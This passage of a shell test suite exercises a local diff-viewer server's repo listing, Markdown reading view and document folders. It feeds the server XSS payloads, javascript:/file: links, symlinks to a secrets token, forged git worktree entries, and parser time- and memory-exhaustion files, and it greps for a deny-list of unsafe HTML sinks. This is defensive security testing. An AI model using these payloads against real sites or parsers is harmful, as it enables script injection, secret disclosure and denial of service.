expect_not "seat g: not the home folder itself" "/home'" "$DV/paths"
expect_not "seat g: not a repo of its own, entered as a worktree" '/outside' "$DV/paths"
expect_not "seat g: not a path through a link" 'trees-link' "$DV/paths"
expect "seat g: nothing cut off" '^False$' <(dj "d['reposCutOff']")
# Seat n (OMARIG-49): with a rig of its own team_home and repos, the shared repos are where rigs up
# clones each rig's repos, every rig's, each folder once; a top-level repo no rig uses isn't one.
N="$WORK/home/work/n"
mkdir -p "$N" "$WORK/home/tn/projects/p3/repo"
gitc "$WORK/home/tn/projects/p3/repo" init -q -b main
team $'repos:\n  - name: s1\n  - name: s2'
printf '  - name: team-n\n    spec: rigs/example-team/rig.yaml\n    team_home: ~/tn\n    repos:\n      - name: p3\n      - name: s1\n' >>"$WORK/home/rigs/rigs.yaml"
printf 'n@x\t%s\n' "$N" >>"$DV/panes"
dv GET /s/n@x/diff.json
expect "seat n, a rig with its own team_home and repos: 200" '^status=200$'
expect "seat n: the shared repos are both rigs' clones, each once" "^\\['~/tn/projects/p3/repo', '~/work/s1', '~/work/s2'\\]$" \
  <(dj "sorted(r['path'] for r in d['repos'] if r['group'] == 'shared' and not r['worktree'])")
expect "seat n: a team home's clone is titled with its project, not repo (OMARIG-135)" '^p3$' \
  <(dj "next(r['name'] for r in d['repos'] if r['path'] == '~/tn/projects/p3/repo')")
expect "seat n: a clone elsewhere keeps its folder name" "^\\['s1', 's2'\\]$" \
  <(dj "sorted(r['name'] for r in d['repos'] if r['path'] in ('~/work/s1', '~/work/s2'))")
# A seat can name a project folder anything (A38): the title is that name, as data only.
HN='<img src=x onerror=1>'
HP="$WORK/home/hx/projects/$HN/repo"
mkdir -p "$HP"
gitc "$HP" init -q -b main
echo x >"$HP/f.txt"
printf 'hn@x\t%s\n' "$HP" >>"$DV/panes"
dv GET /s/hn@x/diff.json
expect "seat hn, a project folder named $HN: its name is the title" '^True$' \
  <(dj "any(r['name'] == '$HN' and r['path'].endswith('/repo') for r in d['repos'])")
dv GET /s/hn@x/
expect "seat hn: the page has the name only escaped" '\\u003cimg src=x onerror=1\\u003e' "$DV/body"
expect_not "seat hn: no <img tag from the name in the page" '<img src=x' "$DV/body"
# Only the team home's layout is relabelled: a clone named repo elsewhere keeps its name.
WR="$WORK/home/work/repo"
mkdir -p "$WR"
gitc "$WR" init -q -b main
printf 'wr@x\t%s\n' "$WR" >>"$DV/panes"
dv GET /s/wr@x/diff.json
expect "seat wr: a clone ~/work/repo, not below projects, keeps the title repo" '^repo$' \
  <(dj "next(r['name'] for r in d['repos'] if r['path'] == '~/work/repo')")
# The status colours are on the badge only, not on the file's whole row (OMARIG-135).
expect "page style: each status colour is on the badge" '^4$' \
  <(grep -oE '\.badge\.st-[NMDR] \{ background' "$REPO_ROOT/vm/omarig-diffview.css" | wc -l)
expect_not "page style: no status colour without the badge" '(^|[ }])\.st-[NMDR] *\{' "$REPO_ROOT/vm/omarig-diffview.css"
sed -i '/^    repos:$/,$d' "$WORK/home/rigs/rigs.yaml"
printf '    repos:\n      - name: p3\n' >>"$WORK/home/rigs/rigs.yaml"
sed -i 's|^  - name: team-a$|&\n    repos: []|' "$WORK/home/rigs/rigs.yaml"
dv GET /s/n@x/diff.json
expect "seat n, the top-level repos used by no rig: only the rig's own clone" "^\\['~/tn/projects/p3/repo'\\]$" \
  <(dj "[r['path'] for r in d['repos'] if r['group'] == 'shared']")
team $'repos:\n  - name: s1\n  - name: s2'
# Seat h (rework review): 100 forged entries of directories that aren't worktrees: at most 40 are
# looked at (git calls), so a forged list can't start unbounded git work. git lists the linked
# worktrees by path, so the real one (a0) is among the 40 and the other 39 are forged.
H="$WORK/home/work/h"
mkdir -p "$H/r" "$WORK/forged"
gitc "$H/r" init -q -b main; echo base >"$H/r/f.txt"; gitc "$H/r" add -A; gitc "$H/r" commit -qm init
gitc "$H/r" worktree add -q -b a0 "$WORK/forged/a0"
for i in $(seq 1 100); do
  mkdir -p "$WORK/forged/d$i"
  cp -r "$H/r/.git/worktrees/a0" "$H/r/.git/worktrees/f$i"
  echo "$WORK/forged/d$i/.git" >"$H/r/.git/worktrees/f$i/gitdir"
done
printf 'h@x\t%s\n' "$H" >>"$DV/panes"
stub git 'echo "$*" >>"'"$DV"'/git.log"; exec /usr/bin/git "$@"'
: >"$DV/git.log"
dv GET /s/h@x/diff.json
rm -f "$WORK/bin/git"
expect "seat h, 100 forged entries: 200" '^status=200$'
expect "seat h, 100 forged entries: none shown, the real worktree is" "^\\['r', 'a0'\\]$" <(dj "[r['name'] for r in d['repos'] if r['group'] == 'own']")
expect "seat h, 100 forged entries: at most 40 looked at" '^39$' <(grep -c -- "-C $WORK/forged/d" "$DV/git.log")
# The home folder made a real linked worktree of the repo (~/.git naming it): the home rule alone
# keeps it off the page, which would otherwise list the home's own files. The forged entries go
# first (prune: their .git files don't exist), so the home is among the entries looked at.
gitc "$H/r" worktree prune
expect "seat h: the forged entries pruned" '^2$' <(/usr/bin/git -C "$H/r" worktree list | wc -l)
gitc "$H/r" worktree add -q -b hw "$WORK/hw"
mv "$WORK/hw/.git" "$WORK/home/.git"
echo "$WORK/home/.git" >"$H/r/.git/worktrees/hw/gitdir"
echo note >"$WORK/home/secret-note.txt"
dv GET /s/h@x/diff.json
expect "seat h, the home a real worktree of the repo: git agrees" "^$WORK/home\$" <(/usr/bin/git -C "$WORK/home" rev-parse --show-toplevel 2>&1)
dj "[r['path'] for r in d['repos']]" >"$DV/paths"
expect_not "seat h, the home a real worktree of the repo: not shown" "/home'" "$DV/paths"
expect_not "seat h, the home a real worktree of the repo: none of its files" 'secret-note' "$DV/body"
rm -f "$WORK/home/.git" "$WORK/home/secret-note.txt"
rm -rf "$WORK/hw"
gitc "$H/r" worktree prune
# Seat j: the main clone and its linked worktree side by side, the worktree first in folder order:
# the label "(worktree)" stays with the linked one.
J="$WORK/home/work/j"
mkdir -p "$J/z"
gitc "$J/z" init -q -b main; echo base >"$J/z/f.txt"; gitc "$J/z" add -A; gitc "$J/z" commit -qm init
gitc "$J/z" worktree add -q -b feat "$J/a-wt"
printf 'j@x\t%s\n' "$J" >>"$DV/panes"
dv GET /s/j@x/diff.json
expect "seat j: the main clone isn't labelled a worktree, the linked one is" "^\\[\\('a-wt', True, 'feat'\\), \\('z', False, 'main'\\)\\]$" \
  <(dj "sorted((r['name'], r['worktree'], r['branch']) for r in d['repos'] if r['group'] == 'own')")
# A forged entry through a link to the main clone, on a branch of its own, doesn't relabel it: the
# label comes from git's first entry for the folder, and git names the main worktree first. Seat
# j2's folder is the main clone itself, so its own list is the one read.
ln -s "$J/z" "$WORK/j-link"
cp -r "$J/z/.git/worktrees/a-wt" "$J/z/.git/worktrees/fz"
echo "$WORK/j-link/.git" >"$J/z/.git/worktrees/fz/gitdir"
echo 'ref: refs/heads/release-signed-off' >"$J/z/.git/worktrees/fz/HEAD"
printf 'j2@x\t%s\n' "$J/z" >>"$DV/panes"
dv GET /s/j2@x/diff.json
expect "seat j2, a forged entry linking to the main clone: the label stays" "^\\[\\('a-wt', True, 'feat'\\), \\('z', False, 'main'\\)\\]$" \
  <(dj "sorted((r['name'], r['worktree'], r['branch']) for r in d['repos'] if r['group'] == 'own')")
rm "$WORK/j-link"
gitc "$J/z" worktree prune
dv GET /s/f@x/diff.json
expect "seat f, 39 own and 3 shared: 40 in all" '^40$' <(dj "len(d['repos'])")
expect "seat f, 39 own and 3 shared: the own first, then one shared" '^39 1$' <(dj "'%d %d' % (sum(r['group'] == 'own' for r in d['repos']), sum(r['group'] == 'shared' for r in d['repos']))")
expect "seat f, 39 own and 3 shared: the rest is cut off" '^True$' <(dj "d['reposCutOff']")
for i in 40 41; do mkdir -p "$F/r$i"; gitc "$F/r$i" init -q -b main; done
dv GET /s/f@x/diff.json
expect "seat f, 41 own: 40 own, no shared" '^40 0$' <(dj "'%d %d' % (sum(r['group'] == 'own' for r in d['repos']), sum(r['group'] == 'shared' for r in d['repos']))")
expect "seat f, 41 own: cut off" '^True$' <(dj "d['reposCutOff']")
rm -rf "$WORK/home/rigs"
[ -d "$WORK/rigs.keep" ] && mv "$WORK/rigs.keep" "$WORK/home/rigs"
dv GET /s/a@x/diff.json
expect "seats one after another: a's data is still a's" '^\[.r1.\]$' <(dj "[r['name'] for r in d['repos']]")
expect "seats one after another: no file of b in a" '^0$' <(dj "sum(f['path'].startswith('src/') for r in d['repos'] for f in r['files'])")

# The reading view's tests need markdown-it-py (Ubuntu's python3-markdown-it; docs/dev/testing.md),
# with the python3 the server runs.
if PATH="$WORK/bin:/usr/bin:/bin" python3 -I -c 'import markdown_it' 2>/dev/null; then
  # The Markdown reading view (OMARIG-99, A38): seat k's repo has .md files of every kind; md.json
  # reads one only when asked, below the repo the server found, without following a link, and
  # parses it with markdown-it-py in a child process into a closed tree.
  M="$WORK/home/work/k"
  mkdir -p "$M/doc/sub" "$WORK/outside-docs"
  echo 'CANARY-SECRET' >"$WORK/canary.txt"
  echo 'CANARY-SECRET' >"$WORK/outside-docs/x.md"
  D="$M/doc"
  gitc "$D" init -q -b main
  printf '# Committed\n' >"$D/README.md"
  printf 'old\n' >"$D/old.md"
  printf 'gone\n' >"$D/gone.md"
  printf 'in sub\n' >"$D/sub/x.md"
  printf 'was a file\n' >"$D/dir.md"
  ln -s "$WORK/canary.txt" "$D/link.md"
  gitc "$D" add -A
  gitc "$D" commit -qm init
  printf '# Working tree\n\nA *list*:\n\n- one\n- two\n\n| a | b |\n|:--|--:|\n| 1 | 2 |\n\n```sh\necho hi\n```\n\n> quoted\n\n[site](https://example.invalid/ok)\n' >"$D/README.md"
  gitc "$D" mv old.md new.md
  rm "$D/gone.md"
  printf 'untracked\n' >"$D/notes.md"
  printf '# Upper\n' >"$D/UPPER.MD"
  printf 'plain\n' >"$D/plain.txt"
  printf 'ignored.md\n' >"$D/.git/info/exclude"
  echo 'CANARY-SECRET' >"$D/ignored.md"
  printf 'bin\0ary\n' >"$D/bin.md"
  python3 -c 'print("# big\n" + "x" * (64 * 1024))' >"$D/big.md"
  printf 'crlf\r\nline\rlone \xff\xfe bytes\n' >"$D/bytes.md"
  python3 -c 'import sys; sys.stdout.write("> " * 30 + "deep\n")' >"$D/deep.md"
  python3 -c 'import sys; sys.stdout.write(("[![" * 30000)[:64 * 1024])' >"$D/slow.md"
  python3 -c 'import sys; sys.stdout.write(("_a" * 32768)[:64 * 1024])' >"$D/greedy.md"
  python3 -c 'import sys; sys.stdout.write(("[a]: b\n" * 10000)[:64 * 1024])' >"$D/refs.md"
  printf '[x][a]\n\n[a]: https://example.invalid/ref\n' >"$D/refuse.md"
  cat >"$D/evil.md" <<'EOF'
# Evil

<script>alert(1)</script>

<img src=x onerror=alert(1)>

<iframe src=//example.invalid></iframe>

</script><script>alert(2)</script>

[a](javascript:alert(1)) [b](JaVa	ScRiPt:alert(1)) [c](data:text/html,<b>x</b>) [d](//example.invalid) [e](file.md) [f](#top) [g](vbscript:x)

![pic](http://example.invalid/x.png) ![pic2](javascript:alert(1))

<http://example.invalid> [**bold** <i>link</i>](https://example.invalid/ok) [m](mailto:a@example.invalid)
EOF
  # A FIFO in place of a tracked file makes git fail for its whole repo ("cannot hash"), so it
  # sits in a repo of its own, the second of the seat.
  Z="$M/zz"
  mkdir -p "$Z"
  gitc "$Z" init -q -b main
  printf 'was a file\n' >"$Z/fifo.md"
  gitc "$Z" add -A
  gitc "$Z" commit -qm init
  rm "$Z/fifo.md"
  mkfifo "$Z/fifo.md"
  rm "$D/dir.md"
  mkdir "$D/dir.md"
  rm -r "$D/sub"
  ln -s "$WORK/outside-docs" "$D/sub"
  printf 'a@x\t%s\nk@x\t%s\n' "$A" "$M" >"$DV/panes"
  # mdq <path, percent-encoded> [repo index]: md.json for seat k's repo
  mdq() { dv GET "/s/k@x/md.json?repo=${2:-0}&path=$1"; }
  # mdtree <python expression over t, the tree>: its value
  mdtree() { dj "(lambda t: $1)(d['tree'])"; }

  dv GET /s/k@x/diff.json
  expect "reading view: offered for a changed, a new, a renamed .md and .MD" '^new.md notes.md README.md UPPER.MD$' \
    <(dj "' '.join(sorted((f['path'] for f in d['repos'][0]['files'] if f['md'] and f['path'] in ('README.md', 'new.md', 'notes.md', 'UPPER.MD', 'plain.txt')), key=str.lower))")
  expect "reading view: a renamed .md is R" '^R$' <(dfile new.md "['status']")
  expect "reading view: not for a deleted .md" '^False$' <(dfile gone.md "['md']")
  expect "reading view: not for a binary .md" '^False$' <(dfile bin.md "['md']")
  expect "reading view: not for another file" '^False$' <(dfile plain.txt "['md']")
  expect_not "reading view: diff.json builds no tree" '"tree"' "$DV/body"

  mdq README.md
  expect "md.json: 200" '^status=200$'
  expect "md.json: JSON" '^Content-Type: application/json; charset=utf-8$'
  expect "md.json: the CSP unchanged, byte for byte" "^Content-Security-Policy: default-src 'none'; script-src 'self'; style-src 'self' 'unsafe-inline'; connect-src 'self'; base-uri 'none'; form-action 'none'; frame-ancestors 'none'$"
  expect "md.json: not cached" '^Cache-Control: no-store$'
  expect "md.json: the blocks in order" "^\\['h', 'p', 'ul', 'table', 'code', 'quote', 'p'\\]$" <(mdtree "[n['t'] for n in t]")
  expect "md.json: the working tree's text, not the committed one" '^Working tree$' <(mdtree "t[0]['c'][0]['x']")
  expect "md.json: emphasis" "^em$" <(mdtree "t[1]['c'][1]['t']")
  expect "md.json: the list's items" '^one two$' <(mdtree "' '.join(i[0]['c'][0]['x'] for i in t[2]['items'])")
  expect "md.json: the table's alignment and cells" "^\\['left', 'right'\\] a 2$" <(mdtree "'%s %s %s' % (t[3]['align'], t[3]['head'][0][0]['x'], t[3]['rows'][0][1][0]['x'])")
  expect "md.json: the code block with its language" '^sh echo hi$' <(mdtree "t[4]['lang'] + ' ' + t[4]['x'].strip()")
  expect "md.json: a link" '^https://example.invalid/ok$' <(mdtree "t[6]['c'][0]['href']")
  mdq new.md
  expect "md.json: a renamed file under its new name" '^old$' <(mdtree "t[0]['c'][0]['x']")
  mdq notes.md
  expect "md.json: an untracked file" '^untracked$' <(mdtree "t[0]['c'][0]['x']")
  mdq UPPER.MD
  expect "md.json: .MD counts" '^Upper$' <(mdtree "t[0]['c'][0]['x']")
  mdq bytes.md
  expect "md.json: CR, lone CR and invalid UTF-8 don't fail it" '^True$' <(mdtree "'crlf' in str(t) and '\\ufffd' in str(t)")

  # The malicious document: only the closed set of nodes, no image source, links only http(s)/mailto,
  # and the script, the handler and javascript: only as text.
  mdq evil.md
  cat >"$DV/evil.py" <<'EOF'
import json, sys
tree = json.load(open(sys.argv[1]))["tree"]
keys = {"h": {"t", "n", "c"}, "p": {"t", "c"}, "code": {"t", "lang", "x"}, "quote": {"t", "c"},
        "ul": {"t", "items"}, "ol": {"t", "start", "items"}, "table": {"t", "align", "head", "rows"},
        "hr": {"t"}, "text": {"t", "x"}, "em": {"t", "c"}, "strong": {"t", "c"}, "del": {"t", "c"},
        "a": {"t", "href", "c"}, "img": {"t", "alt"}, "br": {"t"}}
bad, hrefs, outside = [], [], []
def walk(v, key=None):
    if isinstance(v, dict):
        if v.get("t") not in keys or set(v) - keys[v["t"]]:
            bad.append(v)
        if v.get("t") == "a":
            hrefs.append(v["href"])
        for k, x in v.items():
            walk(x, k)
    elif isinstance(v, list):
        for x in v:
            walk(x, key)
    elif isinstance(v, str) and key not in ("x", "alt"):
        outside.append(v)
walk(tree)
loud = [s for s in outside if any(w in s.lower() for w in ("script", "onerror", "javascript", "x.png", "iframe"))]
print("bad=%d hrefs=%s loud=%d" % (len(bad), sorted(hrefs), len(loud)))
EOF
  expect "malicious document: closed set, only http(s)/mailto links, the rest text only" \
    "^bad=0 hrefs=\\['http://example.invalid', 'https://example.invalid/ok', 'mailto:a@example.invalid'\\] loud=0\$" \
    <(python3 "$DV/evil.py" "$DV/body" 2>&1)
  expect "malicious document: <script> is text" '^True$' <(mdtree "any('<script>alert(1)</script>' in n['c'][0]['x'] for n in t if n['t'] == 'p')")
  expect "malicious document: an image is its alt text, no source" "^\\[\\{'t': 'img', 'alt': 'pic'\\}\\]$" <(mdtree "[x for n in t for x in n.get('c', []) if x['t'] == 'img'][:1]")
  expect "malicious document: a refused link is its source text" '^True$' <(mdtree "any('[d](//example.invalid)' in x.get('x', '') for n in t for x in n.get('c', []))")
  expect "malicious document: markup in a link's text stays text" '^True$' <(mdtree "any(x['t'] == 'a' and '<i>' in str(x['c']) for n in t for x in n.get('c', []))")

  # The read: never through a link, only a regular file, within the limit; a note for the file instead.
  for case in "link.md:0:a link to a file outside the repo" "sub%2Fx.md:0:a folder that became a link to outside" \
    "fifo.md:1:a FIFO" "dir.md:0:a folder named .md"; do
    mdq "${case%%:*}" "$(echo "$case" | cut -d: -f2)"
    expect "md.json, ${case##*:}: the note" '^not shown: not a regular file in the repo$' <(dj "d['note']")
    expect_not "md.json, ${case##*:}: no canary" 'CANARY' "$DV/body"
  done
  mdq big.md
  expect "md.json, over 64 KiB: the note, no tree" '^too large for the reading view \(over 64 KiB\) False$' <(dj "d['note'] + ' ' + str('tree' in d)")
  expect "md.json, over 64 KiB: a note the page keeps" '^True$' <(dj "d['final']")
  mdq gone.md
  expect "md.json, a deleted file: a note the page asks again after" '^False$' <(dj "d['final']")
  mdq bin.md
  expect "md.json, a NUL byte: binary" '^not shown: a binary file$' <(dj "d['note']")
  for case in "gone.md:a deleted file" "..%2Fcanary.md:a path out of the repo" "nothere.md:a file git doesn't list" "ignored.md:an ignored file" "docs%2Fx.md:a path in a folder git doesn't list"; do
    mdq "${case%%:*}"
    expect "md.json, ${case#*:}: not found" '^not found in the repo any more; reload the page$' <(dj "d['note']")
  done
  mdq README.md 7
  expect "md.json, a repo index past the list: not found" '^not found in the repo any more; reload the page$' <(dj "d['note']")
  mdq deep.md
  cat >"$DV/depth.py" <<'EOF'
import json, sys
def depth(nodes):
    return max([0] + [1 + depth(n["c"]) if n["t"] == "quote" else 0 for n in nodes])
t = json.load(open(sys.argv[1]))["tree"]
print(depth(t), "deep" in json.dumps(t))
EOF
  expect "md.json, quotes 30 deep: at most 20 levels, the rest text" '^20 True$' <(python3 "$DV/depth.py" "$DV/body" 2>&1)
  for q in '' 'repo=0' 'path=a.md' 'repo=0&path=a.txt' 'repo=0&path=a.md&x=1' 'repo=0&repo=0&path=a.md' 'repo=x&path=a.md' 'repo=0&path=%ff.md' 'repo=0&path=a%00.md' 'repo=1234&path=a.md'; do
    dv GET "/s/k@x/md.json${q:+?$q}"
    expect "md.json?$q: 404" '^status=404$'
  done

  # A hostile file the library is slow on (64 KiB of "[![", about 6 s here): its request ends within
  # the child's timeout plus a margin, and meanwhile diff.json (another slot) still answers.
  cat >"$DV/slow.py" <<'EOF'
import http.client, json, sys, threading, time
port, out = int(sys.argv[1]), {}
def get(name, path):
    start = time.time()
    c = http.client.HTTPConnection("127.0.0.1", port, timeout=60)
    c.request("GET", path, headers={"Host": "127.0.0.1:17434"})
    r = c.getresponse()
    body = r.read()
    out[name] = (r.status, time.time() - start, time.time(), body)
md = threading.Thread(target=get, args=("md", "/s/k@x/md.json?repo=0&path=slow.md"))
md.start()
time.sleep(0.3)
get("diff", "/s/k@x/diff.json")
md.join()
doc = json.loads(out["md"][3])
print("md=%d in-time=%s diff=%d diff-first=%s answer=%s" % (out["md"][0], out["md"][1] < 8, out["diff"][0],
      out["diff"][2] < out["md"][2] or out["md"][1] < 1, "note" if "note" in doc else "tree"))
EOF
  expect "a slow file: answered in time, diff.json not held up" '^md=200 in-time=True diff=200 diff-first=True answer=(note|tree)$' \
    <(python3 "$DV/slow.py" "$DV_PORT" 2>&1)
  mdq README.md
  expect "after a slow file: the next one still answers" '^Working tree$' <(mdtree "t[0]['c'][0]['x']")
  # The library takes gigabytes for some 64 KiB files (runs of "_a"): the child's memory is capped.
  mdq greedy.md
  expect "md.json, a file the library takes gigabytes for: the memory note, kept" \
    '^too complex for the reading view \(over 256 MiB of memory\) True$' <(dj "d['note'] + ' ' + str(d['final'])")
  # The reference rule is off: 64 KiB of definitions parse in time (with it on, not in 20 s), and a
  # reference-style link stays text.
  mdq refs.md
  expect "md.json, 64 KiB of reference definitions: a tree, in time" '^tree$' <(dj "'tree' if 'tree' in d else d['note']")
  mdq refuse.md
  expect "md.json, a reference-style link: text, no link" '^True 0$' \
    <(dj "'%s %d' % ('[x][a]' in json.dumps(d['tree']), json.dumps(d['tree']).count('\"t\": \"a\"'))")

  # The functions themselves: the timeout's note, the read's refusals, the link rule (both layers).
  # vmfn <python with m, the helper as a module>: runs it
  vmfn() {
    HOME="$WORK/home" PATH="$WORK/bin:/usr/bin:/bin" python3 -I -c 'import importlib.machinery, importlib.util, sys
loader = importlib.machinery.SourceFileLoader("omarig_vm", sys.argv[1])
m = importlib.util.module_from_spec(importlib.util.spec_from_loader("omarig_vm", loader))
loader.exec_module(m)
exec(sys.argv[2])' "$WORK/opt/omarig-vm" "$@" 2>&1
  }
  expect "a parse over the time limit: killed, only the note" '^None took too long to show \(over 5 seconds\)$' \
    <(vmfn 'm.DIFF_MD_SECONDS = 0.3; print(*m.diff_md_parse(open(sys.argv[3]).read()))' "$D/slow.md")
  expect "the read: an empty, a . or .. component, a NUL: refused" '^4$' \
    <(vmfn "print(sum(m.diff_md_read('$D', p) == (None, m.DIFF_MD_NOT_REGULAR) for p in ('a//b.md', './README.md', '../doc/README.md', 'README.md\\0')))")
  expect "the read: a regular file in the repo" '^True$' <(vmfn "print(m.diff_md_read('$D', 'README.md')[0].startswith(b'# Working'))")
  expect "the link rule: http, https, mailto in any case" '^True True True True$' \
    <(vmfn "print(*(m.diff_md_href(h) for h in ('http://a.example', 'https://a.example/x?y=1', 'mailto:a@example.invalid', 'HTTPS://A.EXAMPLE')))")
  expect "the link rule: everything else refused" '^0$' \
    <(vmfn "print(sum(m.diff_md_href(h) for h in ('javascript:alert(1)', 'JaVaScRiPt:x', ' https://a', 'https://a b', 'https://a\\tb', 'https://a<b', 'https://a\"b', 'https://a\\\\b', 'data:text/html,x', 'vbscript:x', 'file:///etc/passwd', '//a.example', '#top', 'file.md', 'https:\\x00//a', None, 'h' * 4097)))")
  # The page's copy of the rule, run under node (the dev VM has it) when it's there.
  if command -v node >/dev/null 2>&1; then
    sed -n '/^  function mdHref(href) {$/,/^  }$/p' "$REPO_ROOT/vm/omarig-diffview.js" >"$DV/href.js"
    cat >>"$DV/href.js" <<'EOF'
var ok = ["http://a.example", "https://a.example/x?y=1", "mailto:a@example.invalid", "HTTPS://A.EXAMPLE"];
var no = ["javascript:alert(1)", "JaVaScRiPt:x", " https://a", "https://a b", "https://a\tb", "https://a<b",
  "https://a\"b", "https://a\\b", "data:text/html,x", "vbscript:x", "file:///etc/passwd", "//a.example", "#top",
  "file.md", "https:\u0000//a", "https://a b", null, 5, "h".repeat(4097)];
console.log(ok.filter(mdHref).length + " " + no.filter(mdHref).length);
EOF
    # command: the suite has a function node() of its own
    expect "the page's link rule: the same answers" '^4 0$' <(command node "$DV/href.js" 2>&1)
  else
    echo "  skip  the page's link rule under node: no node"
  fi
  # One parse at a time, in its own slot, whatever the machine's speed: the module's own handler
  # in-process, its parse held until the test lets it go, and a short wait for the slot.
  cat >"$DV/slot.py" <<'EOF'
import http.client, json, socketserver, threading
held, entered = threading.Event(), threading.Event()
def held_doc(cwd, index, path):
    entered.set()
    held.wait(5)
    return {"tree": []}
m.diff_md_doc, m.diff_seat_cwd, m.DIFF_MD_SECONDS = held_doc, lambda seat: "/nonexistent", 0.3
class Server(socketserver.ThreadingMixIn, socketserver.TCPServer):
    daemon_threads = True
srv = Server(("127.0.0.1", 0), m.diff_handler(17434, "/nonexistent", "/nonexistent"))
threading.Thread(target=srv.serve_forever, daemon=True).start()
def get():
    c = http.client.HTTPConnection("127.0.0.1", srv.server_address[1], timeout=30)
    c.request("GET", "/s/k@x/md.json?repo=0&path=a.md", headers={"Host": "127.0.0.1:17434"})
    d = json.loads(c.getresponse().read())
    return "tree" if "tree" in d else ("busy" if d["note"] == m.DIFF_MD_BUSY else d["note"]), d.get("final") is True
first = []
t = threading.Thread(target=lambda: first.append(get()))
t.start()
entered.wait(5)
second = get()
held.set()
t.join(10)
print("first=%s second=%s final=%s then=%s" % (first[0][0] if first else None, second[0], second[1], get()[0]))
EOF
  expect "one parse at a time: a second waits for the slot, then the busy note the page asks again after; then the slot is free" \
    '^first=tree second=busy final=False then=tree$' <(vmfn "exec(open(sys.argv[3]).read())" "$DV/slot.py")
  # Another version (another distribution or Ubuntu release) only gets a note: its limits need measuring again.
  read -r md_have md_measured < <(vmfn 'import markdown_it; print(markdown_it.__version__, m.DIFF_MD_LIBRARY)')
  if [ "$md_have" = "$md_measured" ]; then
    expect "the library: the version the limits were measured with" '^3\.0\.0$' <(echo "$md_have")
  else
    echo "  note  the library: markdown-it-py $md_have here, the limits were measured with $md_measured (docs/dev/testing.md)"
  fi

  # The page (static, no browser): data never becomes HTML, no element that loads or runs anything.
  expect_not "page script: no HTML sink" 'innerHTML|outerHTML|insertAdjacentHTML|document\.write|eval\(|new Function|setAttribute\("on' "$REPO_ROOT/vm/omarig-diffview.js"
  expect_not "page script: no element that loads or runs something" 'el\("(img|iframe|script|style|input|form|object|embed|link|base|meta)"' "$REPO_ROOT/vm/omarig-diffview.js"
  expect_not "page script: names no other link scheme" "[\"'/^](javascript|data|vbscript|file):" "$REPO_ROOT/vm/omarig-diffview.js"
  expect "page script: links open in a new tab without opener or referrer" 'e\.rel = "noopener noreferrer"' "$REPO_ROOT/vm/omarig-diffview.js"
  # A note that says "try again" (busy, gone) isn't kept; a tree or a note that stays true is.
  expect "page script: keeps only a tree or a note the server marks final (reading view and documents)" '^2$' \
    <(grep -c 'docs\[key\] = doc' "$REPO_ROOT/vm/omarig-diffview.js")
  expect_lit "page script: the reading view keeps only a tree or a final note" \
    'if (doc && (Array.isArray(doc.tree) || doc.final === true)) docs[key] = doc;' "$REPO_ROOT/vm/omarig-diffview.js"
  # Documents (OMARIG-100): the same rule, plus a text; their own key; the path encoded; text only as text.
  expect_lit "page script, documents: keeps only a tree, a text or a final note" \
    'if (doc && (Array.isArray(doc.tree) || typeof doc.text === "string" || doc.final === true)) docs[key] = doc;' \
    "$REPO_ROOT/vm/omarig-diffview.js"
  expect_lit "page script, documents: a key of their own" 'var key = "docs\n" + data.docs[di].path + "\n" + f.path;' "$REPO_ROOT/vm/omarig-diffview.js"
  expect_lit "page script, documents: the path percent-encoded" '"doc.json?doc=" + di + "&path=" + encodeURIComponent(f.path)' "$REPO_ROOT/vm/omarig-diffview.js"
  expect_lit "page script, documents: a text only through textContent, in a pre" 'el("pre", "doc-text", doc.text)' "$REPO_ROOT/vm/omarig-diffview.js"
  expect "page script, documents: a group in the side tree, the main column and the picker" '^3$' \
    <(grep -cE '(, |= )"Documents"' "$REPO_ROOT/vm/omarig-diffview.js")
else
  echo "  skip  the reading view: python3-markdown-it is not installed"
fi
printf 'a@x\t%s\n' "$A" >"$DV/panes"

echo "  document folders (OMARIG-100, A38): the shared directories with docs: true, read without git"
# Seat p has one repo; rigs.yaml marks docs1, docs2 and a missing folder as docs: true, plain not.
# docs1 holds every kind of entry a seat could put there, and links to the VM's secrets.
P="$WORK/home/work/p"
DOC="$WORK/home/work/docs1"
SEC="$WORK/home/.config/omarig/secrets"
mkdir -p "$P/r" "$DOC/sub/inner" "$DOC/.dotdir" "$WORK/home/work/docs2" "$WORK/home/work/plain" "$SEC" "$WORK/home/work/elsewhere"
gitc "$P/r" init -q -b main
echo 'SECRET-TOKEN-VALUE' >"$SEC/TOKEN"
echo 'CANARY-ELSEWHERE' >"$WORK/home/work/elsewhere/x.md"
printf '# Spec\n\nThe result first.\n' >"$DOC/README.md"
printf 'plain text \xff\n' >"$DOC/notes.txt"
printf 'deep\n' >"$DOC/sub/inner/deep.md"
printf 'a\0b' >"$DOC/bin.dat"
python3 -c 'print("x" * 70000)' >"$DOC/big.txt"
printf '# <script>alert(1)</script>\n\n[x](javascript:alert(1))\n' >"$DOC/evil.md"
echo hidden >"$DOC/.hidden.md"
echo hidden >"$DOC/.dotdir/x.md"
ln -s "$SEC/TOKEN" "$DOC/link-secret.md"
ln -s "$SEC" "$DOC/link-secrets-dir"
ln -s "$WORK/home/work/elsewhere" "$DOC/link-out"
ln -s README.md "$DOC/link-in.md"
mkfifo "$DOC/fifo.md"
python3 -c 'import socket, sys; socket.socket(socket.AF_UNIX).bind(sys.argv[1])' "$DOC/sock"
touch "$DOC/bad-$(printf '\xff')name.md" "$DOC/tab$(printf '\t')name.md"
team $'vm_shared_dirs:\n  - path: ~/work/docs1\n    access: read-write\n    docs: true\n  - path: ~/work/plain\n    access: read-write\n  - path: ~/work/docs2\n    docs: true\n  - path: ~/work/docs-missing\n    docs: true'
printf 'p@x\t%s\n' "$P/r" >>"$DV/panes"
dv GET /s/p@x/diff.json
expect "docs: 200" '^status=200$'
expect "docs: the docs: true folders in rigs.yaml's order, the plain one not" \
  "^\\[\\('docs1', '~/work/docs1'\\), \\('docs2', '~/work/docs2'\\), \\('docs-missing', '~/work/docs-missing'\\)\\]$" \
  <(dj "[(f['name'], f['path']) for f in d['docs']]")
expect "docs: the repos are unchanged beside them" "^\\['r'\\]$" <(dj "[r['name'] for r in d['repos']]")
expect "docs: the listing, depth first, names sorted; no dot name, link, FIFO, socket or bad name" \
  "^\\['README.md', 'big.txt', 'bin.dat', 'evil.md', 'notes.txt', 'sub/inner/deep.md'\\]$" <(dj "[f['path'] for f in d['docs'][0]['files']]")
expect "docs: sizes and the md flag" '^\(26, True\) \(70001, False\)$' \
  <(dj "' '.join(str((f['size'], f['md'])) for f in d['docs'][0]['files'] if f['path'] in ('README.md', 'big.txt'))")
